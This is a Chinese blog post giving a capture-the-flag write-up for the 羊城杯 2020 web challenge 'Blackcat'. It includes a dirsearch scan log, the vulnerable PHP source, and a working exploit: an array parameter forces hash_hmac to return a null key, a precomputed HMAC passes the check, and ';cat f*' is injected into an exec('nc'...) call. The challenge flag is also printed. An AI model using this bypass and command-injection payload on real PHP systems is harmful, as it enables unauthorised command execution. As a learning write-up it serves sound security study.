---
title: "[羊城杯 2020] Blackcat：hash_hmac 密钥置空 + nc 命令拼接拿 flag（5 图）"
date: 2026-12-21 21:30:00 +0800
categories: [CTF竞赛]
tags: [CTF, 羊城杯, PHP, hash_hmac, 数组绕过, 命令执行, nc, WP]
---

{% raw %}
羊城杯 2020 的 Web 题 Blackcat，5 张实操截图，关键点是让 hash_hmac 的密钥变成 null。dirsearch 扫出 /flag.php（0B）、/.idea/workspace.xml、/Dockerfile 和 /mail/，源码藏在 mp3 文件里，用 010 Editor 打开解出 PHP 逻辑：POST 的 Black-Cat-Sheriff、One-ear、White-cat-monitor 三个参数，密钥 $clandestine 来自 getenv("clandestine")，若设置了 White-cat-monitor 则再经一次 hash_hmac('sha256', $_POST['White-cat-monitor'], $clandestine) 覆盖；随后校验 hash_hmac('sha256', $_POST['One-ear'], $clandestine) 是否与 Black-Cat-Sheriff 严格相等，通过就执行 exec("nc".$_POST['One-ear'])。绕过办法是把 White-cat-monitor 传成数组，hash_hmac 收到数组触发警告并返回 null，$clandestine 随之置空，于是下面的 hash_hmac 值可以本地提前算出来：hash_hmac('sha256', ';cat f*', null) 等于 34f325915b5364676ea279c70063955267e6d46af6ad76c9723750a8f3f2954e。最终 payload 为 White-cat-monitor[]=lll&Black-Cat-Sheriff=34f325915b5364676ea279c70063955267e6d46af6ad76c9723750a8f3f2954e&One-ear=;cat f*，拼进 exec 后变成 nc;cat f*，读出 flag GWHT{y0u_mu3t_p@y_atTentiou_!0_lt}。

## [羊城杯 2020]Blackcat
![image-20261221210859-d9x9825](https://toxic1-sudo.github.io/assets/posts/yangchengbei2020-blackcat-hmac-null-key-rce/image-20261221210859-d9x9825.png)
爷青回
```
┌──(root㉿kali)-[/tmp]
└─# dirsearch -u http://node4.anna.nssnode.cn:26992/
/usr/lib/python3/dist-packages/dirsearch/dirsearch.py:23: DeprecationWarning: pkg_resources is deprecated as an API. See https://setuptools.pypa.io/en/latest/pkg_resources.html
  from pkg_resources import DistributionNotFound, VersionConflict

  _|. _ _  _  _  _ _|_    v0.4.3
 (_||| _) (/_(_|| (_| )

Extensions: php, aspx, jsp, html, js | HTTP method: GET | Threads: 25 | Wordlist size: 11460

Output File: /tmp/reports/http_node4.anna.nssnode.cn_26992/__26-12-21_08-07-44.txt

Target: http://node4.anna.nssnode.cn:26992/

[08:07:44] Starting:
[08:07:48] 301 -  336B  - /js  ->  http://node4.anna.nssnode.cn:26992/js/
[08:07:49] 403 -  289B  - /.ht_wsr.txt
[08:07:49] 403 -  289B  - /.htaccess.orig
[08:07:49] 403 -  289B  - /.htaccess_extra
[08:07:49] 403 -  289B  - /.htaccess.save
[08:07:49] 403 -  289B  - /.htaccess.bak1
[08:07:49] 403 -  289B  - /.htaccess.sample
[08:07:49] 403 -  289B  - /.htaccess_orig
[08:07:49] 403 -  289B  - /.htaccess_sc
[08:07:49] 403 -  289B  - /.htaccessBAK
[08:07:49] 403 -  289B  - /.htm
[08:07:49] 403 -  289B  - /.htaccessOLD
[08:07:49] 403 -  289B  - /.htaccessOLD2
[08:07:49] 403 -  289B  - /.html
[08:07:49] 403 -  289B  - /.htpasswd_test
[08:07:49] 403 -  289B  - /.httr-oauth
[08:07:49] 403 -  289B  - /.htpasswds
[08:07:49] 301 -  339B  - /.idea  ->  http://node4.anna.nssnode.cn:26992/.idea/
[08:07:49] 403 -  289B  - /.idea/
[08:07:49] 200 -   10B  - /.idea/.name
[08:07:49] 200 -  198B  - /.idea/modules.xml
[08:07:49] 200 -  154B  - /.idea/misc.xml
[08:07:49] 200 -  852B  - /.idea/workspace.xml
[08:08:02] 301 -  337B  - /css  ->  http://node4.anna.nssnode.cn:26992/css/
[08:08:03] 200 -  451B  - /Dockerfile
[08:08:05] 200 -    0B  - /flag.php
[08:08:06] 301 -  337B  - /img  ->  http://node4.anna.nssnode.cn:26992/img/
[08:08:07] 403 -  289B  - /js/
[08:08:09] 301 -  338B  - /mail  ->  http://node4.anna.nssnode.cn:26992/mail/
[08:08:09] 403 -  289B  - /mail/
[08:08:16] 403 -  289B  - /server-status
[08:08:16] 403 -  289B  - /server-status/
[08:08:20] 403 -  289B  - /vendor/

Task Completed
```
![image-20261221210935-rqrtwap](https://toxic1-sudo.github.io/assets/posts/yangchengbei2020-blackcat-hmac-null-key-rce/image-20261221210935-rqrtwap.png)
![image-20261221211008-aew3prj](https://toxic1-sudo.github.io/assets/posts/yangchengbei2020-blackcat-hmac-null-key-rce/image-20261221211008-aew3prj.png)
![image-20261221211030-gvswh6f](https://toxic1-sudo.github.io/assets/posts/yangchengbei2020-blackcat-hmac-null-key-rce/image-20261221211030-gvswh6f.png)
找了半天，原来在mp3里面
直接下载下来放在010
中文会被显示为乱码
```
if(empty($_POST['Black-Cat-Sheriff']) || empty($_POST['One-ear'])){
    die('谁！竟敢踩我一只耳的尾巴！');
}

$clandestine = getenv("clandestine"); //读取env的clandestine为密钥

if(isset($_POST['White-cat-monitor']))
    $clandestine = hash_hmac('sha256', $_POST['White-cat-monitor'], $clandestine);// 可控点White-cat-monitor，如果传入的是数组，则导致$clandestine为null

$hh = hash_hmac('sha256', $_POST['One-ear'], $clandestine);

if($hh !== $_POST['Black-Cat-Sheriff']){
    die('有意瞄准，无意击发，你的梦想就是你要瞄准的目标。相信自己，你就是那颗射中靶心的子弹。');
}

echo exec("nc".$_POST['One-ear']);
```
关键点
```
if(isset($_POST['White-cat-monitor']))
    $clandestine = hash_hmac('sha256', $_POST['White-cat-monitor'], $clandestine);// 可控点White-cat-monitor，如果传入的是数组，则导致$clandestine为null

$hh = hash_hmac('sha256', $_POST['One-ear'], $clandestine); // 如果密钥是NULL,那么$hh就可控
```
如果传入的White-cat-monitor是数组，会导致$clandestine为null，这时就可以预测下面的hash_hmac
payload:
```
<?php
echo hash_hmac('sha256', ';cat f*',null);
```
```
White-cat-monitor[]=lll&Black-Cat-Sheriff=34f325915b5364676ea279c70063955267e6d46af6ad76c9723750a8f3f2954e&One-ear=;cat f*
```
![image-20261221213056-0ww361e](https://toxic1-sudo.github.io/assets/posts/yangchengbei2020-blackcat-hmac-null-key-rce/image-20261221213056-0ww361e.png)
```
GWHT{y0u_mu3t_p@y_atTentiou_!0_lt}
```
{% endraw %}
